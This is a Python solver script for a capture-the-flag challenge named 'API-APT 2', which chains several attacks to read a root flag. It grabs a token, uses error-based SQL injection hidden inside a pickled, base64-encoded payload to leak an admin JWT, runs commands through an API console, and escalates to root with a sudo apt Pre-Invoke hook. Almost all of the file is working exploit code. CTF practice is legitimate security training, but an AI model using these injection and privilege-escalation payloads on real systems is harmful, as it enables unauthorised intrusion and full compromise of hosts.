#!/usr/bin/env python3
"""Solver for API-APT 2 (root flag).

Builds on the API-APT foothold: the same API chain (install_rat -> error-based
SQLi for the admin JWT -> /api/console) gives command execution as `legion`.
`legion` may run `sudo apt`, and apt's `APT::Update::Pre-Invoke` hook runs a
shell command as root (GTFOBins), so we read the root flag through it.

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22031
    python3 solve.py HOST PORT       # remote instance
"""

import base64
import pickle
import re
import sys

import requests

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22031
BASE = f"http://{HOST}:{PORT}"


def main():
    session = requests.Session()

    landing = session.get(f"{BASE}/").text
    vhost = re.search(r"[0-9a-f]{40}\.hacked", landing).group(0)
    headers = {"Host": vhost}

    token = session.post(
        f"{BASE}/api/install_rat",
        headers=headers,
        json={"ip": "1.2.3.4", "timestamp": 1, "machine_id": "0" * 32},
    ).json()["token"]

    def leak(offset):
        payload = (
            f"x',(select updatexml(1,concat(0x7e,(select substring(token,{offset},31) "
            "from JWTs where role=0x61646d696e limit 1)),1)),'x','x','x')-- -"
        )
        fingerprint = {
            "FINGERPRINT_ID": payload,
            "TIMESTAMP": "1",
            "OS_VERSION": "x",
            "DESKTOP_USERNAME": "x",
            "DESKTOP_HASH": "x",
        }
        blob = base64.b64encode(pickle.dumps(fingerprint, protocol=0)).decode()
        resp = session.post(
            f"{BASE}/api/fingerprint",
            headers={**headers, "Authorization": f"Bearer {token}"},
            json={"id": 1, "data": blob},
        )
        match = re.search(r"~([^']*)", resp.json().get("detail", ""))
        return match.group(1) if match else ""

    admin = ""
    offset = 1
    while chunk := leak(offset):
        admin += chunk
        offset += 31
        if len(chunk) < 31:
            break

    def run(cmd):
        resp = session.post(
            f"{BASE}/api/console",
            headers={**headers, "Authorization": f"Bearer {admin}"},
            json={"cmd": cmd},
        ).json()
        return resp.get("output", resp.get("stdout", "") + resp.get("stderr", ""))

    # apt's Pre-Invoke hook runs as root (GTFOBins sudo apt).
    out = run('sudo apt -o APT::Update::Pre-Invoke::="cat /root/root.txt" update 2>&1')
    match = re.search(r"CYBLTZ2026\{[^}]*\}", out)
    print(match.group(0) if match else out.strip())


if __name__ == "__main__":
    main()
